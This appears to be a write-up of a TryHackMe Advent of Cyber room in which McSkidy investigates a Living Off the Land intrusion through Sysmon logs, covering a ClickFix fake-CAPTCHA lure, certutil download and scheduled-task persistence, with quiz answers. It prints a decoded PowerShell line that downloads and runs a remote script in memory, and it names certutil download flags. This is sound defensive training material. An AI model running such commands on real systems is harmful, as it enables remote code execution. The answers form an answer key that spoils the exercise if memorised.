<img width="818" height="452" alt="image" src="https://github.com/user-attachments/assets/fff168a9-6359-44f4-8f66-e5b457da1e3c" /><img width="1905" height="412" alt="18room" src="https://github.com/user-attachments/assets/e9ce0603-2085-4c16-bb47-47684f0fd3e0" />


**Day : 18 Homemade**

**Learn what Living Off the Land (LOTL) attacks are, then help McSkidy investigate an attacker abusing it to stay under the radar.**


**Task : 1 Introduction**

**The Story**

<img width="960" height="150" alt="18 Cover " src="https://github.com/user-attachments/assets/1e5dde4f-cdbb-4beb-8c74-94ed1b466081" />

You are McSkidy, working alone from your SOC hall on generator power. An EDR alert just fired for unusual outbound network activity from WAREVILLE-DSKTP-007, a workstation belonging to Marge Reeves, a control-room technician. No antivirus alerts preceded it.

<img width="600" height="400" alt="18 R img " src="https://github.com/user-attachments/assets/e5ba9574-2cd7-4e40-ae39-2050c2096713" />


Your job is to walk backward through the logs, stage by stage, and reconstruct exactly what the GET Bandits did to this machine before the blackout.
Illustration of GET Bandits phishing McSkidy.

**Learning Objectives**

By the end of this room, you will be able to:

Understand what Living Off the Land (LOTL) is and why attackers abuse trusted Windows tools (LOLBins) instead of custom malware.
Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity.
Analyze Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence.

**Prerequisites**

AoC Day 16 room (Log Analysis)
Sysmon room or basic understanding of Sysmon logs.


**Task : 2 Livving Off the Land**

**What is Living Off the Land?**

McSkidy has pulled a full week of antivirus alerts from Wareville Power Grid's fleet, spanning right up to the moment the lights went out, and finds  zero hits related to the intrusion. Nothing was flagged because the GET Bandits never dropped custom malware on disk. Every tool they used was already sitting on the machine, signed by Microsoft, and used by IT teams every single day.

**This is Living Off the Land (LOTL):** using legitimate, pre-installed, trusted operating system processes, often called LOLBins (Living Off the Land Binaries), to execute malicious code, move inside the network, or exfiltrate data, instead of bringing in custom malware. It's exactly the kind of quiet, patient tradecraft you'd expect from advanced attackers, like the GET Bandits.

Why it works so well against defenses:

The process is digitally signed by Microsoft, or a trusted vendor. This can lure defenders into thinking that the execution is fully legitimate due to that signature.

Traditional AV is signature-based. It looks for known-bad files, not known-good tools being misused.
The activity blends into normal admin noise. The same tools system admins use for legitimate work (PowerShell, Command Prompt (CMD), Scheduled Tasks, certutil, rundll32, etc.).

It leaves less forensic residue. No new executable to reverse-engineer, especially in fileless/memory-only attacks.
This doesn't mean it's undetectable; it means detection has to shift from "is this file bad?" to"is this normal tool being used in an abnormal way?". That shift in thinking is exactly what McSkidy needs right now, with the generator burning fuel and the clock running.

A living reference worth knowing: the LOLBAS project catalogs Windows processes with documented abuse potential (its Unix/Linux counterpart is GTFOBins). You won't memorize it. You'll learn to recognize the pattern of abuse, which is what this room focuses on.

**Answer the questions below**

1. What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?

Ans : LOLBAS


**Task : 3 From Phishing to LOTL Execution**

**From Phishing to Living Off the Land Execution**

It starts, as most intrusions do, with a phishing email, and this one is personal. Marge Reeves received the same town-wide "Winter Paid Leave Program" email as everyone else, but hers came with a link to "confirm" the details: a Wareville Paid Leave Claim Portal page asking her to verify she's human before viewing her payout confirmation.

The page shows what looks like an ordinary CAPTCHA: a checkbox reading "Verify you are human". Clicking it doesn't solve anything. It runs JavaScript code that silently copies a PowerShell command to Marge's clipboard, then swaps in "Additional verification required" instructions:

<img width="1600" height="809" alt="18 R1 img" src="https://github.com/user-attachments/assets/674f21a4-87bb-4196-b8ae-8a8c903e2525" />

This is ClickFix. A fake-CAPTCHA with a "paste-and-run" social engineering technique. There's no exploit or malicious attachment for a mail gateway or AV to flag. Marge does exactly what the page says, and in doing so, runs the attacker's command herself, in her own user context, via the Windows Run dialog (Win + R). To make things worse, Marge is using the Administrator account for her daily work, so the payload runs in this context.

<img width="818" height="452" alt="image" src="https://github.com/user-attachments/assets/54b41f93-c15e-409d-a6b5-0c6bb6cd315a" />


If you want to test by yourself, on the lab machine, there is a replica of the attacker's website under the Wareville Rewards file on the Desktop.

**Investigating the Living Off the Land Execution**

Now that you understand how the attacker tricked Marge, we can start investigating what was executed on her machine. On the Windows host, open the event log file task3-logs.evtx on the Desktop screen. Inside this file we can see Sysmon event logs related to a process execution (Event ID 1) and a network connection executed by this same process (Event ID 3).


<img width="1583" height="1276" alt="image" src="https://github.com/user-attachments/assets/38f2f50a-189d-4ad8-a8d0-7db8339bd661" />

Let's start by opening the Event ID 1 (process creation) event:

<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/f2c247f5-6803-40ac-b88a-817190849f84" />


As you observed, the PowerShell process executed an encoded command that we can't read! This is a Base64 encoded command. You can decode it using tools, such as CyberChef using the recipe "From Base64" followed by "Decode Text" with the UTF-16LE (1200) encoding. After decoding it you should see the following command:


**IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')**

**Note:** The URL above was defanged.

This is a classic PowerShell download. In plain terms, the code reaches out to the internet, grabs a code file, and runs it immediately. It hands that script to a command called Invoke-Expression (or IEX for short), which runs everything straight from the computer's memory.

Now, by opening the Event ID 3, you can confirm that the PowerShell command was successfully executed and made a network connection to the GET Bandits malicious server:


<img width="2290" height="920" alt="image" src="https://github.com/user-attachments/assets/4a532c98-2143-4d77-9afe-6372d4980430" />


Since the code is never saved as a file on the hard drive, a normal antivirus that checks files has nothing to catch. Before moving forward, let's review the signals you have spotted:

**Answer the questions below**

1. Which process is the parent of powershell.exe in the Sysmon log?

Ans : explorer.exe

2. After decoding the Base64 command, what URL does the script attempt to download from?

Ans : http://179.197.236.7/update.ps1

3. Which PowerShell command did the attacker use to run the downloaded script directly in memory?

Ans : IEX


**Task : 4 Downloading the Malicious Executable**

**Downloading Files with LOLBins**

The update.ps1 code the attackers used has only one job: to fetch the real second stage of the attack. To do this, it uses another LOLBin called certutil.exe. This is a normal Windows tool meant for working with certificates, but it also happens to be able to download files using a parameter called -urlcache. Attackers love tricks like this because the tool is already on the system and looks harmless, so it rarely raises alarms.

But certutil.exe is just one way to download files with a LOLBin. There are several other legitimate Windows tools that can do the same thing, such as:

**bitsadmin.exe:** a tool for managing background file transfers (like Windows updates), which can be told to download a file from a web address.
**curl.exe:** a legitimate download tool built into Windows, commonly used to grab files from websites.
**mshta.exe:** designed to run HTML application files, but it can fetch and execute content straight from a URL.

**Investigating the Malicious Download**

Open the event log file task4-logs.evtx on the Desktop screen. Inside this file we can see Sysmon event logs related to the process execution (Event ID 1), the network connection executed by this same process (Event ID 3), and the file download in the host (Event ID 11).


<img width="1584" height="1272" alt="image" src="https://github.com/user-attachments/assets/edd9f300-88a8-4502-8fee-c7812efa06d7" />


Start with the Sysmon Event ID 1 (Process Creation) log event:


<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/1542d4b7-53a0-4d09-948e-16200c51e82f" />


Seconds later, the same process successfully made a network connection. Look at the Sysmon Event ID 3 (Network Connection) log event:

<img width="2060" height="900" alt="image" src="https://github.com/user-attachments/assets/7f989147-e01d-4201-a4b4-9b605bc70f11" />


Lastly, a file was created in the system, matching the target file in the attacker's web server, indicating the file download was successful. Look at the Sysmon Event ID 11 (File Created) log event:


<img width="2060" height="480" alt="image" src="https://github.com/user-attachments/assets/cbfce748-476c-4592-989c-04b43e8ee3c8" />


certutil.exe is genuinely used by legitimate sysadmins. If you only look at the process name, you will never suspect that this can be an attack. You need the combination of parent process, arguments, and destination address to make the call and spot the attacker using a legitimate tool to download their malicious code.

**Answer the questions below**

1. What certutil flag combination is being abused here to download a file instead of caching a certificate?

Ans : -urlcache -split -f

2. Where is the file written to disk as a result of the command?

Ans : C:\Windows\stage2.exe


**Task : 5 Keeping Acess**

**Keeping Access Using LOLBins**

With stage2.exe staged in C:\Windows\, the GET Bandits need it to survive a reboot or a cleanup attempt. This is called persistence, and to achieve it they register a scheduled task, another everyday admin tool disguised to blend in.

A scheduled task is just a job Windows runs automatically at a set time or event, like when the computer starts up or a user logs in. Windows and businesses use them constantly for harmless things like nightly backups. The catch is that attackers can create their own task to quietly relaunch their malware, so even after a reboot or a kill, it simply starts back up.

**Investigating the Malicious Scheduled Task**

Open the event log file task5-logs.evtx on the Desktop screen. Inside this file we can see Sysmon event logs related to the process execution (Use a filter to show logs with Event ID 1).


<img width="1582" height="1267" alt="image" src="https://github.com/user-attachments/assets/f823c251-5715-4ae5-bdb5-7c0fc0ec83ea" />

As you can see below, the attacker created a scheduled task, with a similar name to a legitimate Windows update process, to run every time a user logs on:

<img width="2550" height="1230" alt="image" src="https://github.com/user-attachments/assets/6221f912-3937-4763-8bb4-8f2b352f4d47" />

Wrapping it up
Back at the SOC hall, McSkidy now has what she needed: a full picture of how the GET Bandits got a foothold at Wareville Power Grid, all without tripping a single AV alert, or even using any shady tools. Let's recap how the attacker used legitimate Windows utilities to compromise the infrastructure:


<img width="600" height="469" alt="image" src="https://github.com/user-attachments/assets/e19ec0fc-0d8d-4d57-b989-7a6f97faef25" />


Answer the questions below to conclude your investigation alongside McSkidy!

If you want to explore these ideas further, here are two rooms worth checking out:

**Red team perspective:** See the opposite approach to Living Off the Land, where attackers bring their own exploitation toolkit, in Metasploit: The Basics.
**Blue team perspective:** Learn why detecting attacker behaviour is more effective than blocking hashes or tools in Pyramid of Pain.

**Thirsty for More?**

Enjoyed today's Advent of Cyber room? Keep your cyber learning journey going with a matching mobile exercise in the TryHackMe app! Check it out here.

**Answer the questions below**

1. What native Windows utility is used to establish persistence in this stage?

Ans : schtasks.exe

2. What user context does the scheduled task run as?

Ans : SYSTEM






